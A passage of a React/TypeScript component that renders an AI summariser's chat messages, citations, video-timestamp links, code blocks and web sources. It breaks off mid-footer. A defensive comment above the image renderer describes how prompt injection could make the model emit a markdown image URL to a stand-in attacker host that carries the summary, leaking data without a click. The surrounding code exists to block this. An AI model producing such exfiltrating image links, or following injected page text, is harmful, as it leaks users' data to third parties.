import React, { memo, useMemo, useState } from 'react';
import type { Components } from 'react-markdown';
import ReactMarkdown from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { AnimatePresence, m } from 'motion/react';
import {
  Check,
  Copy,
  RotateCcw,
  Sparkles,
  AlertCircle,
  LayoutGrid,
  FileText,
  Play,
  Globe,
  ExternalLink,
  ChevronDown,
  Info,
  Share2,
} from 'lucide-react';
import type {
  ChatMessage,
  IUIViewStateEntry,
  PageParagraph,
  VideoFrameCaptureResult,
  VideoMeta,
} from '../types';
import { extractDomain, sanitizeHttpUrl } from '../lib/webSearchRouting';
import { rehypeLiteHighlight } from '../lib/rehypeLiteHighlight';
import { preprocessMarkdownForCjk, remarkCjkEmphasis } from '../lib/remarkCjkEmphasis';
import { extractFollowUps } from '../lib/prompts';
import {
  hasIntelligentUIBlocks,
  parseMessageSegments,
  segmentsToCleanMarkdown,
} from '../lib/iui';
import {
  buildVideoMarkdownParts,
  hasVideoFrameMarkers,
  stripVideoFramesToMarkdown,
} from '../lib/videoKeyframes';
import { computeMessageTokenSpeed, formatTokenSpeed } from '../lib/contextUsage';
import { EASE_FUNCTIONAL, LIST_ITEM_VARIANTS, POPOVER_VARIANTS } from '../lib/motion';
import { localizePromptNameById, useI18n } from '../lib/i18n';
import { formatTimestamp, parseTimestampToSeconds } from '../lib/extractors/common';
import { PixelLoader } from './PixelLoader';
import { PromptIcon } from './PromptIcon';
import { ThinkingTrace } from './ThinkingTrace';
import { IntelligentUIBlock } from './iui/IntelligentUIBlock';
import { VideoFrameCard } from './VideoFrameCard';

interface StreamingMessageProps {
  message: ChatMessage;
  isFirstMessage?: boolean;
  isVideo?: boolean;
  videoKeyframesEnabled?: boolean;
  tabId?: number;
  videoMeta?: VideoMeta;
  paragraphs: PageParagraph[];
  showThinkingTrace: boolean;
  onCiteClick: (index: number, snippet?: string) => void;
  onSeekVideo?: (seconds: number) => void;
  onSeekVideoCapture?: (seconds: number) => Promise<VideoFrameCaptureResult | null>;
  onFollowUpClick: (question: string) => void;
  onRegenerate: (messageId: string) => void;
  onCopy: (text: string) => void;
  onShareTelegraph?: (messageId: string) => void;
  onViewStateChange?: (entry: IUIViewStateEntry) => void;
}

interface ResolvedCitationItem {
  idx: number;
  para: PageParagraph;
}

function CitationPillButton({
  item,
  onCiteClick,
  isZh,
}: {
  item: ResolvedCitationItem;
  onCiteClick: (index: number, snippet?: string) => void;
  isZh: boolean;
}) {
  const { idx, para } = item;
  const hasTimestamp = typeof para.startTime === 'number';
  const tsLabel = hasTimestamp ? formatTimestamp(para.startTime!) : null;

  return (
    <button
      type="button"
      onClick={() => onCiteClick(idx, para.text)}
      title={
        hasTimestamp && tsLabel
          ? isZh
            ? `跳转视频至 ${tsLabel}：${para.text.slice(0, 80)}`
            : `Seek video to ${tsLabel}: ${para.text.slice(0, 80)}`
          : isZh
            ? `定位到原网页第 ${idx} 段：${para.text.slice(0, 80)}`
            : `Jump to paragraph ${idx}: ${para.text.slice(0, 80)}`
      }
      className={
        hasTimestamp
          ? 'fm-pressable zephyr-seek-pill inline-flex items-center justify-center gap-[3px] align-baseline mx-[2px] px-[6px] py-[1px] rounded-[6px] font-mono-tabular text-[10.5px] font-semibold leading-tight cursor-pointer'
          : 'fm-pressable zephyr-cite-pill inline-flex items-center justify-center align-baseline mx-[1.5px] px-[5.5px] py-[0.5px] rounded-[5px] font-mono-tabular text-[10.5px] font-semibold leading-tight cursor-pointer'
      }
    >
      {hasTimestamp && <Play strokeWidth={2.2} className="w-[8.5px] h-[8.5px] fill-current shrink-0" />}
      <span>{tsLabel ?? idx}</span>
    </button>
  );
}

function CitationCluster({
  items,
  onCiteClick,
  isZh,
}: {
  items: ResolvedCitationItem[];
  onCiteClick: (index: number, snippet?: string) => void;
  isZh: boolean;
}) {
  const [expanded, setExpanded] = useState(false);

  if (items.length === 1) {
    return <CitationPillButton item={items[0]} onCiteClick={onCiteClick} isZh={isZh} />;
  }

  const extraCount = items.length - 1;
  const extraLabels = items
    .slice(1)
    .map((it) => (typeof it.para.startTime === 'number' ? formatTimestamp(it.para.startTime) : String(it.idx)))
    .join(isZh ? '、' : ', ');

  if (!expanded) {
    return (
      <span className="inline-flex items-baseline">
        <CitationPillButton item={items[0]} onCiteClick={onCiteClick} isZh={isZh} />
        <button
          type="button"
          onClick={() => setExpanded(true)}
          title={
            isZh
              ? `展开其余 ${extraCount} 处引用（${extraLabels}）`
              : `Show ${extraCount} more citation${extraCount > 1 ? 's' : ''} (${extraLabels})`
          }
          className="fm-pressable zephyr-cite-more inline-flex items-center justify-center align-baseline mx-[1px] px-[4.5px] py-[0.5px] rounded-[5px] font-mono-tabular text-[10px] font-medium leading-tight cursor-pointer"
        >
          +{extraCount}
        </button>
      </span>
    );
  }

  return (
    <span className="inline-flex flex-wrap items-baseline">
      {items.map((item) => (
        <CitationPillButton key={item.idx} item={item} onCiteClick={onCiteClick} isZh={isZh} />
      ))}
    </span>
  );
}

const CITE_CLUSTER_PATTERN =
  '\\[\\d{1,3}(?:\\s*[,，、]\\s*\\d{1,3})*\\](?:\\s*[,，、]?\\s*\\[\\d{1,3}(?:\\s*[,，、]\\s*\\d{1,3})*\\])*';
const TEXT_CITE_TOKEN_RE = new RegExp(`(${CITE_CLUSTER_PATTERN})`, 'g');
const VIDEO_CITE_TOKEN_RE = new RegExp(
  `(${CITE_CLUSTER_PATTERN}|\\[\\d{1,2}:\\d{2}(?::\\d{2})?\\]|[（(]\\d{1,2}:\\d{2}(?::\\d{2})?[)）])`,
  'g',
);

function parseCitationCluster(
  token: string,
  paragraphMap: Map<number, PageParagraph>,
): ResolvedCitationItem[] | null {
  const bracketMatches = token.match(/\[\d{1,3}(?:\s*[,，、]\s*\d{1,3})*\]/g);
  if (!bracketMatches || bracketMatches.length === 0) return null;

  const resolved: ResolvedCitationItem[] = [];
  const seen = new Set<number>();

  for (const bracket of bracketMatches) {
    const nums = bracket.match(/\d{1,3}/g);
    if (!nums || nums.length === 0) continue;
    // For comma-joined brackets like [1, 2], require every number to be a valid paragraph index
    // so ordinary prose arrays like [0, 1] are never mistakenly rewritten.
    if (nums.length > 1 && nums.some((n) => !paragraphMap.has(Number(n)))) {
      return null;
    }
    for (const raw of nums) {
      const idx = Number(raw);
      if (seen.has(idx)) continue;
      const para = paragraphMap.get(idx);
      if (!para) continue;
      seen.add(idx);
      resolved.push({ idx, para });
    }
  }

  return resolved.length > 0 ? resolved : null;
}

function renderTextWithCitations(
  text: string,
  paragraphMap: Map<number, PageParagraph>,
  onCiteClick: (index: number, snippet?: string) => void,
  isZh: boolean,
  isVideo?: boolean,
  onSeekVideo?: (seconds: number) => void,
): React.ReactNode {
  const tokenRegex = isVideo && onSeekVideo ? VIDEO_CITE_TOKEN_RE : TEXT_CITE_TOKEN_RE;

  const parts = text.split(tokenRegex);
  if (parts.length === 1) return text;

  return parts.map((part, i) => {
    if (!part) return null;

    if (part.startsWith('[') && !part.includes(':')) {
      const cluster = parseCitationCluster(part, paragraphMap);
      if (cluster) {
        return (
          <CitationCluster
            key={`cite-${cluster[0].idx}-${i}`}
            items={cluster}
            onCiteClick={onCiteClick}
            isZh={isZh}
          />
        );
      }
      return part;
    }

    if (isVideo && onSeekVideo) {
      const tsMatch = part.match(/^[\[(（](\d{1,2}:\d{2}(?::\d{2})?)[\])）]$/);
      if (tsMatch) {
        const seconds = parseTimestampToSeconds(tsMatch[1]);
        if (seconds !== null) {
          const tsDisplay = formatTimestamp(seconds);
          return (
            <button
              key={`ts-${seconds}-${i}`}
              type="button"
              onClick={() => onSeekVideo(seconds)}
              title={
                isZh
                  ? `跳转视频至 ${tsDisplay}`
                  : `Seek video to ${tsDisplay}`
              }
              className="fm-pressable zephyr-seek-pill inline-flex items-center justify-center gap-[3px] align-baseline mx-[2px] px-[6px] py-[1px] rounded-[6px] font-mono-tabular text-[10.5px] font-semibold leading-tight cursor-pointer"
            >
              <Play strokeWidth={2.2} className="w-[8.5px] h-[8.5px] fill-current shrink-0" />
              <span>{tsDisplay}</span>
            </button>
          );
        }
      }
    }

    return part;
  });
}

function injectCitations(
  children: React.ReactNode,
  paragraphMap: Map<number, PageParagraph>,
  onCiteClick: (index: number, snippet?: string) => void,
  isZh: boolean,
  isVideo?: boolean,
  onSeekVideo?: (seconds: number) => void,
): React.ReactNode {
  return React.Children.map(children, (child) => {
    if (typeof child === 'string') {
      return renderTextWithCitations(child, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo);
    }
    if (React.isValidElement<{ children?: React.ReactNode }>(child)) {
      if (child.type === 'code' || child.type === 'pre') {
        return child;
      }
      if (child.props.children) {
        return React.cloneElement(child, {
          children: injectCitations(
            child.props.children,
            paragraphMap,
            onCiteClick,
            isZh,
            isVideo,
            onSeekVideo,
          ),
        });
      }
    }
    return child;
  });
}

function extractTextContent(node: React.ReactNode): string {
  if (typeof node === 'string' || typeof node === 'number') return String(node);
  if (Array.isArray(node)) return node.map(extractTextContent).join('');
  if (React.isValidElement<{ children?: React.ReactNode }>(node)) {
    return extractTextContent(node.props.children);
  }
  return '';
}

function extractCodeLanguage(children: React.ReactNode): string {
  const first = Array.isArray(children) ? children[0] : children;
  if (React.isValidElement<{ className?: string }>(first) && first.props.className) {
    const match = first.props.className.match(/language-([a-z0-9+#.-]+)/i);
    if (match) return match[1].toLowerCase();
  }
  return 'code';
}

function CodeBlock({
  children,
  onCopy,
}: {
  children?: React.ReactNode;
  onCopy: (text: string) => void;
}) {
  const { t } = useI18n();
  const [copied, setCopied] = useState(false);
  const language = extractCodeLanguage(children);

  const handleCopyCode = () => {
    const raw = extractTextContent(children).replace(/\n$/, '');
    if (!raw) return;
    onCopy(raw);
    setCopied(true);
    window.setTimeout(() => setCopied(false), 1600);
  };

  return (
    <div
      className="my-3 rounded-[10px] border overflow-hidden"
      style={{
        backgroundColor: 'var(--code-bg)',
        borderColor: 'var(--border-subtle)',
      }}
    >
      <div
        className="flex items-center justify-between gap-2 px-3 py-1.5 border-b"
        style={{
          backgroundColor: 'var(--code-header-bg)',
          borderColor: 'var(--border-subtle)',
        }}
      >
        <span
          className="font-mono-tabular text-[11px] font-medium select-none truncate"
          style={{ color: 'var(--text-muted)' }}
        >
          {language}
        </span>
        <button
          type="button"
          onClick={handleCopyCode}
          className="fm-pressable inline-flex items-center gap-1 px-2 py-0.5 rounded-[6px] text-[11.5px] hover:bg-[var(--bg-hover)] cursor-pointer shrink-0"
          style={{ color: copied ? 'var(--success)' : 'var(--text-secondary)' }}
          title={t('复制代码', 'Copy code')}
        >
          {copied ? (
            <Check strokeWidth={2} className="w-3.5 h-3.5" />
          ) : (
            <Copy strokeWidth={1.85} className="w-3.5 h-3.5" />
          )}
          <span>{copied ? t('已复制', 'Copied') : t('复制', 'Copy')}</span>
        </button>
      </div>
      <pre>{children}</pre>
    </div>
  );
}

const REHYPE_PLUGINS = [rehypeLiteHighlight];
const REMARK_PLUGINS: NonNullable<React.ComponentProps<typeof ReactMarkdown>['remarkPlugins']> = [
  [remarkGfm, { singleTilde: false }],
  remarkCjkEmphasis,
];

function isOverviewHeading(children: React.ReactNode): boolean {
  return /^(概述|总览|导语|核心结论|overview|tl;?dr)$/i.test(extractTextContent(children).trim());
}

interface MarkdownSegmentProps {
  md: string;
  paragraphMap: Map<number, PageParagraph>;
  onCiteClick: (index: number, snippet?: string) => void;
  onCopy: (text: string) => void;
  isZh: boolean;
  isVideo?: boolean;
  onSeekVideo?: (seconds: number) => void;
}

/**
 * Memoized markdown renderer: `components` stays referentially stable so react-markdown does not
 * remount every subtree per token, and unchanged (already finished) segments skip re-parsing entirely.
 */
const MarkdownSegment = memo(function MarkdownSegment({
  md,
  paragraphMap,
  onCiteClick,
  onCopy,
  isZh,
  isVideo,
  onSeekVideo,
}: MarkdownSegmentProps) {
  const components = useMemo<Components>(
    () => ({
      pre: ({ children }) => <CodeBlock onCopy={onCopy}>{children}</CodeBlock>,
      table: ({ children }) => (
        <div className="overflow-x-auto my-2">
          <table>{children}</table>
        </div>
      ),
      h2: ({ children }) => (
        <h2 data-overview-heading={isOverviewHeading(children) ? 'true' : undefined}>
          {injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo)}
        </h2>
      ),
      h3: ({ children }) => (
        <h3 data-overview-heading={isOverviewHeading(children) ? 'true' : undefined}>
          {injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo)}
        </h3>
      ),
      h4: ({ children }) => (
        <h4 data-overview-heading={isOverviewHeading(children) ? 'true' : undefined}>
          {injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo)}
        </h4>
      ),
      p: ({ children }) => (
        <p>{injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo)}</p>
      ),
      li: ({ children }) => (
        <li>{injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo)}</li>
      ),
      blockquote: ({ children }) => (
        <blockquote>
          {injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo)}
        </blockquote>
      ),
      td: ({ children }) => (
        <td>{injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo)}</td>
      ),
      th: ({ children }) => (
        <th>{injectCitations(children, paragraphMap, onCiteClick, isZh, isVideo, onSeekVideo)}</th>
      ),
      a: ({ href, children }) => {
        const safeHref = sanitizeHttpUrl(href);
        if (!safeHref) {
          return <span>{children}</span>;
        }
        return (
          <a
            href={safeHref}
            target="_blank"
            rel="noopener noreferrer"
            className="underline decoration-dotted underline-offset-2 hover:opacity-80"
            style={{ color: 'var(--cite-fg)' }}
          >
            {children}
          </a>
        );
      },
      // Never auto-load remote images from model output: a prompt-injected page could make the model
      // emit ![](https://attacker/?d=<summary>) and exfiltrate data with zero clicks. Render a link instead.
      img: ({ src, alt }) => {
        const safeSrc = sanitizeHttpUrl(typeof src === 'string' ? src : undefined);
        const label = alt?.trim() || (safeSrc ? extractDomain(safeSrc) : '') || (isZh ? '图片' : 'image');
        if (!safeSrc) return <span>{label}</span>;
        return (
          <a
            href={safeSrc}
            target="_blank"
            rel="noopener noreferrer"
            className="underline decoration-dotted underline-offset-2 hover:opacity-80"
            style={{ color: 'var(--cite-fg)' }}
          >
            {isZh ? `[图片] ${label}` : `[Image] ${label}`}
          </a>
        );
      },
    }),
    [paragraphMap, onCiteClick, onCopy, isZh, isVideo, onSeekVideo],
  );

  const processedMd = useMemo(() => preprocessMarkdownForCjk(md), [md]);

  return (
    <div className="zephyr-md">
      <ReactMarkdown remarkPlugins={REMARK_PLUGINS} rehypePlugins={REHYPE_PLUGINS} components={components}>
        {processedMd}
      </ReactMarkdown>
    </div>
  );
});

export const StreamingMessage = memo(function StreamingMessage({
  message,
  isFirstMessage = false,
  isVideo = false,
  videoKeyframesEnabled = true,
  tabId,
  videoMeta,
  paragraphs,
  showThinkingTrace,
  onCiteClick,
  onSeekVideo,
  onSeekVideoCapture,
  onFollowUpClick,
  onRegenerate,
  onCopy,
  onShareTelegraph,
  onViewStateChange,
}: StreamingMessageProps) {
  const { locale, isZh, t } = useI18n();
  const [copied, setCopied] = useState(false);
  const [showPlainText, setShowPlainText] = useState(false);
  const [expandWebSources, setExpandWebSources] = useState(false);
  const [telemetryHover, setTelemetryHover] = useState(false);
  const [telemetryPinned, setTelemetryPinned] = useState(false);
  const showTelemetry = telemetryHover || telemetryPinned;

  const paragraphMap = useMemo(() => {
    const map = new Map<number, PageParagraph>();
    for (const p of paragraphs) map.set(p.index, p);
    return map;
  }, [paragraphs]);

  const cleanText = useMemo(
    () =>
      message.role === 'assistant'
        ? extractFollowUps(message.content).cleanText
        : '',
    [message.role, message.content],
  );

  const segments = useMemo(
    () => (message.role === 'assistant' ? parseMessageSegments(cleanText) : []),
    [message.role, cleanText],
  );
  const hasIUI = useMemo(() => hasIntelligentUIBlocks(segments), [segments]);
  const isStreaming = message.status === 'streaming';
  const canAutoInjectFrames = Boolean(
    isVideo &&
      videoKeyframesEnabled &&
      videoMeta &&
      videoMeta.subtitleSource !== 'description' &&
      videoMeta.subtitleSource !== 'none',
  );
  const renderedMarkdownParts = useMemo(() => {
    // Zero per-token allocation/scanning overhead while streaming
    if (isStreaming || !isVideo || message.role !== 'assistant') return null;
    const map = new Map<number, ReturnType<typeof buildVideoMarkdownParts>>();
    // Track whether any markdown segment ends up containing frames
    let totalFrames = 0;
    segments.forEach((seg, idx) => {
      if (seg.kind !== 'markdown') return;
      const parts = buildVideoMarkdownParts(seg.content, {
        isStreaming: false,
        autoKeyframes: canAutoInjectFrames && totalFrames === 0,
        paragraphMap,
        durationSec: videoMeta?.durationSec,
      });
      totalFrames += parts.filter((p) => p.kind === 'frame').length;
      map.set(idx, parts);
    });
    return { map, totalFrames };
  }, [isStreaming, isVideo, message.role, segments, canAutoInjectFrames, paragraphMap, videoMeta?.durationSec]);

  const hasExplicitFrames = useMemo(
    () => Boolean(!isStreaming && isVideo && hasVideoFrameMarkers(cleanText)),
    [isStreaming, isVideo, cleanText],
  );
  const hasFrames = hasExplicitFrames || Boolean(renderedMarkdownParts && renderedMarkdownParts.totalFrames > 0);
  const hasRichView = hasIUI || hasFrames;
  // Plain-markdown export is only needed for the plain view / copy; avoid re-deriving it per token
  const plainMarkdown = useMemo(() => {
    if (!showPlainText) return cleanText;
    const base = hasIUI ? segmentsToCleanMarkdown(segments) : cleanText;
    return hasExplicitFrames ? stripVideoFramesToMarkdown(base) : base;
  }, [hasIUI, hasExplicitFrames, showPlainText, segments, cleanText]);

  if (message.hidden) {
    if (isFirstMessage) return null;
    const inferredBuiltinId =
      message.displayPromptId ||
      (message.displayPromptName === '默认总结'
        ? 'builtin-summary'
        : message.displayPromptName === '精简速览'
          ? 'builtin-tldr'
          : message.displayPromptName === '深度拆解'
            ? 'builtin-deep'
            : message.displayPromptName === '技术拆解'
              ? 'builtin-tech'
              : 'custom');
    const isBuiltin =
      message.displayPromptBuiltin ?? inferredBuiltinId.startsWith('builtin-');

    const displayDividerName = message.displayPromptName
      ? localizePromptNameById(inferredBuiltinId, message.displayPromptName, locale)
      : undefined;

    return (
      <m.div
        variants={LIST_ITEM_VARIANTS}
        initial="initial"
        animate="animate"
        className="flex items-center gap-3 pt-2 pb-0.5 select-none"
        role="separator"
      >
        <span
          className="h-px flex-1"
          style={{ backgroundColor: 'var(--border-strong)' }}
        />
        {displayDividerName ? (
          <span
            className="inline-flex items-center gap-1.5 px-2.5 py-0.5 rounded-full border text-[11.5px] font-medium shrink-0"
            style={{
              backgroundColor: 'var(--bg-surface)',
              borderColor: 'var(--border-strong)',
              color: 'var(--text-secondary)',
            }}
          >
            <PromptIcon
              template={{ id: inferredBuiltinId, isBuiltin }}
              className="w-3.5 h-3.5 shrink-0"
            />
            <span>{displayDividerName}</span>
          </span>
        ) : (
          <span
            className="w-1.5 h-1.5 rounded-full shrink-0"
            style={{ backgroundColor: 'var(--border-strong)' }}
          />
        )}
        <span
          className="h-px flex-1"
          style={{ backgroundColor: 'var(--border-strong)' }}
        />
      </m.div>
    );
  }

  if (message.role === 'user') {
    return (
      <m.div
        variants={LIST_ITEM_VARIANTS}
        initial="initial"
        animate="animate"
        className={`flex justify-end ${isFirstMessage ? '' : 'pt-5 border-t'}`}
        style={isFirstMessage ? undefined : { borderColor: 'var(--border-subtle)' }}
      >
        <div
          className="max-w-[88%] rounded-[12px] rounded-tr-[4px] px-3 py-2 leading-relaxed border"
          style={{
            fontSize: 'var(--zephyr-content-font-size, 13.5px)',
            backgroundColor: 'var(--bg-subtle)',
            borderColor: 'var(--border-subtle)',
            color: 'var(--text-primary)',
          }}
        >
          {message.displayPromptName && (
            <div
              className="mb-1 inline-flex items-center gap-1 text-[11px] font-medium px-1.5 py-0.5 rounded-[5px]"
              style={{
                backgroundColor: 'var(--accent-soft)',
                color: 'var(--text-primary)',
              }}
            >
              <Sparkles strokeWidth={1.85} className="w-3 h-3" />
              {localizePromptNameById(
                message.displayPromptId || 'custom',
                message.displayPromptName,
                locale,
              )}
            </div>
          )}
          <div className="whitespace-pre-wrap break-words">{message.content}</div>
        </div>
      </m.div>
    );
  }

  const isLoadingImages = Boolean(
    isStreaming && message.steps?.some((s) => s.id === 'step-images' && s.status === 'running'),
  );
  const isSearchingWeb = Boolean(
    isStreaming && message.steps?.some((s) => s.id === 'step-web-search' && s.status === 'running'),
  );
  const webSources = message.webSources || [];

  const totalTokens =
    message.usage && (message.usage.inputTokens || message.usage.outputTokens)
      ? (message.usage.inputTokens || 0) + (message.usage.outputTokens || 0)
      : undefined;
  const cachedTokens =
    message.usage?.cachedInputTokens && message.usage.cachedInputTokens > 0
      ? message.usage.cachedInputTokens
      : undefined;
  const cacheHitPct =
    cachedTokens && message.usage?.inputTokens && message.usage.inputTokens > 0
      ? Math.min(100, Math.round((cachedTokens / message.usage.inputTokens) * 100))
      : undefined;
  const tokenSpeed = !isStreaming ? computeMessageTokenSpeed(message) : null;
  const hasTelemetry = Boolean(
    message.modelLabel ||
      totalTokens !== undefined ||
      cachedTokens !== undefined ||
      message.durationMs !== undefined ||
      tokenSpeed,
  );

  const handleCopy = () => {
    const base = hasIUI ? segmentsToCleanMarkdown(segments) : cleanText;
    onCopy(hasExplicitFrames ? stripVideoFramesToMarkdown(base) : base);
    setCopied(true);
    window.setTimeout(() => setCopied(false), 1600);
  };

  const renderMarkdownBlock = (md: string, key: string) => (
    <MarkdownSegment
      key={key}
      md={md}
      paragraphMap={paragraphMap}
      onCiteClick={onCiteClick}
      onCopy={onCopy}
      isZh={isZh}
      isVideo={isVideo}
      onSeekVideo={onSeekVideo}
    />
  );

  const renderMarkdownWithVideoFrames = (md: string, segIdx: number, keyPrefix: string) => {
    if (isStreaming) {
      const displayMd =
        isVideo && md.includes('[[')
          ? buildVideoMarkdownParts(md, { isStreaming: true, autoKeyframes: false })
              .map((p) => (p.kind === 'markdown' ? p.content : ''))
              .join('')
          : md;
      return renderMarkdownBlock(displayMd, keyPrefix);
    }
    const parts = renderedMarkdownParts?.map.get(segIdx);
    if (!parts || (parts.length === 1 && parts[0].kind === 'markdown')) {
      return renderMarkdownBlock(parts?.[0]?.kind === 'markdown' ? parts[0].content : md, keyPrefix);
    }
    return (
      <div key={keyPrefix} className="space-y-2">
        {parts.map((part, pIdx) =>
          part.kind === 'markdown' ? (
            renderMarkdownBlock(part.content, `${keyPrefix}-md-${pIdx}`)
          ) : (
            <VideoFrameCard
              key={`${keyPrefix}-frame-${part.frame.seconds}-${pIdx}`}
              seconds={part.frame.seconds}
              timestamp={part.frame.timestamp}
              caption={part.frame.caption}
              tabId={tabId}
              videoMeta={videoMeta}
              onSeekAndCapture={onSeekVideoCapture}
            />
          ),
        )}
      </div>
    );
  };

  return (
    <m.div
      variants={LIST_ITEM_VARIANTS}
      initial="initial"
      animate="animate"
      className="group"
    >
      {showThinkingTrace || Boolean(message.thinking?.trim()) ? (
        <ThinkingTrace
          steps={message.steps}
          thinking={message.thinking}
          isStreaming={isStreaming}
          startedAt={message.createdAt}
          durationMs={message.durationMs}
        />
      ) : (
        isStreaming &&
        !cleanText && (
          <div className="mb-2 py-0.5">
            <PixelLoader
              label={
                isLoadingImages
                  ? t('读取正文图片中', 'Reading page images')
                  : isSearchingWeb
                    ? t('联网检索中', 'Searching web')
                    : t('生成中', 'Generating')
              }
              startedAt={message.createdAt}
              compact
            />
          </div>
        )
      )}

      {cleanText && (
        showPlainText && hasRichView ? (
          renderMarkdownBlock(plainMarkdown, 'plain-md')
        ) : (
          <div className="space-y-3">
            {segments.map((seg, idx) =>
              seg.kind === 'markdown' ? (
                renderMarkdownWithVideoFrames(seg.content, idx, `md-${idx}`)
              ) : (seg.isClosed || !isStreaming) && seg.widgets.length === 0 ? (
                // Unparseable / unknown block: fall back to showing the raw payload rather than dropping it
                seg.raw.trim() ? renderMarkdownBlock(`\`\`\`json\n${seg.raw.trim()}\n\`\`\``, `iui-raw-${idx}`) : null
              ) : (
                <IntelligentUIBlock
                  key={`iui-${idx}`}
                  messageId={message.id}
                  segmentIndex={idx}
                  widgets={seg.widgets}
                  isClosed={seg.isClosed || !isStreaming}
                  hasPartialTail={seg.hasPartialTail}
                  paragraphMap={paragraphMap}
                  onCiteClick={onCiteClick}
                  onSeekVideo={isVideo ? onSeekVideo : undefined}
                  onAsk={onFollowUpClick}
                  onViewStateChange={onViewStateChange}
                />
              ),
            )}
          </div>
        )
      )}

      {message.status === 'error' && message.error && (
        <div
          className="mt-2 flex items-start gap-2 rounded-[9px] border px-2.5 py-2 text-[12px]"
          style={{
            backgroundColor: 'var(--danger-soft)',
            borderColor: 'var(--border-subtle)',
            color: 'var(--danger)',
          }}
        >
          <AlertCircle className="w-4 h-4 shrink-0 mt-0.5" />
          <div className="min-w-0 flex-1 break-words">{message.error}</div>
        </div>
      )}

      {message.status === 'done' && message.finishReason && (
        <div
          className="mt-1.5 flex items-center gap-1.5 text-[11.5px]"
          style={{ color: 'var(--warning)' }}
        >
          <AlertCircle strokeWidth={1.85} className="w-3.5 h-3.5 shrink-0" />
          <span>
            {message.finishReason === 'length'
              ? t('已达最大输出 Token 上限，回答被截断', 'Truncated: hit Max Output Tokens')
              : message.finishReason === 'content_filter'
                ? t('部分内容被安全策略过滤', 'Partially blocked by a safety filter')
                : t('连接提前结束，回答可能不完整', 'Connection ended early; answer may be incomplete')}
          </span>
        </div>
      )}

      {message.notices && message.notices.length > 0 && (
        <div className="mt-1.5 space-y-0.5 text-[11.5px]" style={{ color: 'var(--text-muted)' }}>
          {message.notices.map((n) => (
            <div key={n} className="flex items-start gap-1.5">
              <Info strokeWidth={1.85} className="w-3.5 h-3.5 shrink-0 mt-px" />
              <span>{n}</span>
            </div>
          ))}
        </div>
      )}

      {message.status === 'aborted' && (
        <div
          className="mt-1.5 text-[11.5px]"
          style={{ color: 'var(--text-muted)' }}
        >
          {t('已中止生成', 'Generation stopped')}
        </div>
      )}

      {/* External Web Search Sources (collapsed by default to preserve reading viewport) */}
      {webSources.length > 0 && (
        <div className="mt-2.5">
          <button
            type="button"
            onClick={() => setExpandWebSources((v) => !v)}
            className="fm-pressable inline-flex items-center gap-1.5 px-2.5 py-1 rounded-[8px] border text-[11.5px] hover:bg-[var(--bg-subtle)] cursor-pointer transition-colors"
            style={{
              backgroundColor: expandWebSources ? 'var(--tool-web-bg)' : 'var(--bg-surface)',
              borderColor: expandWebSources ? 'var(--tool-web-border)' : 'var(--border-subtle)',
              color: expandWebSources ? 'var(--tool-web-fg)' : 'var(--text-secondary)',
            }}
          >
            <Globe strokeWidth={1.6} className="w-3.5 h-3.5 shrink-0" />
            <span className="font-medium">
              {isZh
                ? `联网参考来源 (${webSources.length})`
                : `Web Sources (${webSources.length})`}
            </span>
            <ChevronDown
              strokeWidth={1.75}
              className={`w-3.5 h-3.5 shrink-0 transition-transform duration-150 ${
                expandWebSources ? 'rotate-180' : ''
              }`}
            />
          </button>

          <AnimatePresence initial={false}>
            {expandWebSources && (
              <m.div
                key="web-sources-list"
                initial={{ height: 0, opacity: 0 }}
                animate={{
                  height: 'auto',
                  opacity: 1,
                  transition: {
                    height: { duration: 0.2, ease: EASE_FUNCTIONAL },
                    opacity: { duration: 0.16, delay: 0.04 },
                  },
                }}
                exit={{
                  height: 0,
                  opacity: 0,
                  transition: {
                    opacity: { duration: 0.1 },
                    height: { duration: 0.16, delay: 0.04, ease: EASE_FUNCTIONAL },
                  },
                }}
                className="overflow-hidden"
              >
                <div className="pt-2 flex flex-wrap gap-1.5">
                  {webSources.map((src, sIdx) => {
                    const safeUrl = sanitizeHttpUrl(src.url);
                    if (!safeUrl) return null;
                    const domain = src.siteName || extractDomain(safeUrl);
                    return (
                      <a
                        key={`${safeUrl}-${sIdx}`}
                        href={safeUrl}
                        target="_blank"
                        rel="noopener noreferrer"
                        title={src.snippet ? `${src.title}\n${src.snippet}` : src.title}
                        className="fm-pressable inline-flex items-center gap-1.5 max-w-full px-2 py-1 rounded-[7px] border text-[11.5px] hover:bg-[var(--bg-subtle)] transition-colors"
                        style={{
                          backgroundColor: 'var(--bg-surface)',
                          borderColor: 'var(--border-subtle)',
                          color: 'var(--text-secondary)',
                        }}
                      >
                        <span
                          className="font-mono-tabular text-[10px] font-semibold px-1 py-[0.5px] rounded shrink-0"
                          style={{
                            backgroundColor: 'var(--bg-subtle)',
                            color: 'var(--text-muted)',
                          }}
                        >
                          {sIdx + 1}
                        </span>
                        <span
                          className="truncate max-w-[160px]"
                          style={{ color: 'var(--text-primary)' }}
                        >
                          {src.title}
                        </span>
                        <span
                          className="text-[10.5px] truncate max-w-[90px] shrink-0"
                          style={{ color: 'var(--text-muted)' }}
                        >
                          {domain}
                        </span>
                        <ExternalLink strokeWidth={1.75} className="w-3 h-3 shrink-0 opacity-60" />
                      </a>
                    );
                  })}
                </div>
              </m.div>
            )}
          </AnimatePresence>
        </div>
      )}

      {/* Action & telemetry footer */}
      {!isStreaming && (cleanText || message.status === 'error') && (
        <div
          className="mt-3 pt-1 flex items-center justify-between gap-2 text-[12px]"
          style={{ color: 'var(--text-muted)' }}
        >
          <div className="flex items-center gap-1 shrink-0">
            {cleanText && (
              <button
                type="button"
                onClick={handleCopy}
                className="fm-pressable inline-flex items-center gap-1.5 px-2 py-1 rounded-[7px] whitespace-nowrap hover:bg-[var(--bg-subtle)] hover:text-[var(--text-primary)] cursor-pointer"
                style={{ color: copied ? 'var(--success)' : 'var(--text-secondary)' }}
              >
                {copied ? (
                  <Check strokeWidth={2} className="w-3.5 h-3.5 shrink-0" />
                ) : (
                  <Copy strokeWidth={1.85} className="w-3.5 h-3.5 shrink-0" />
                )}
                <span>{copied ? t('已复制', 'Copied') : t('复制', 'Copy')}</span>
              </button>
            )}
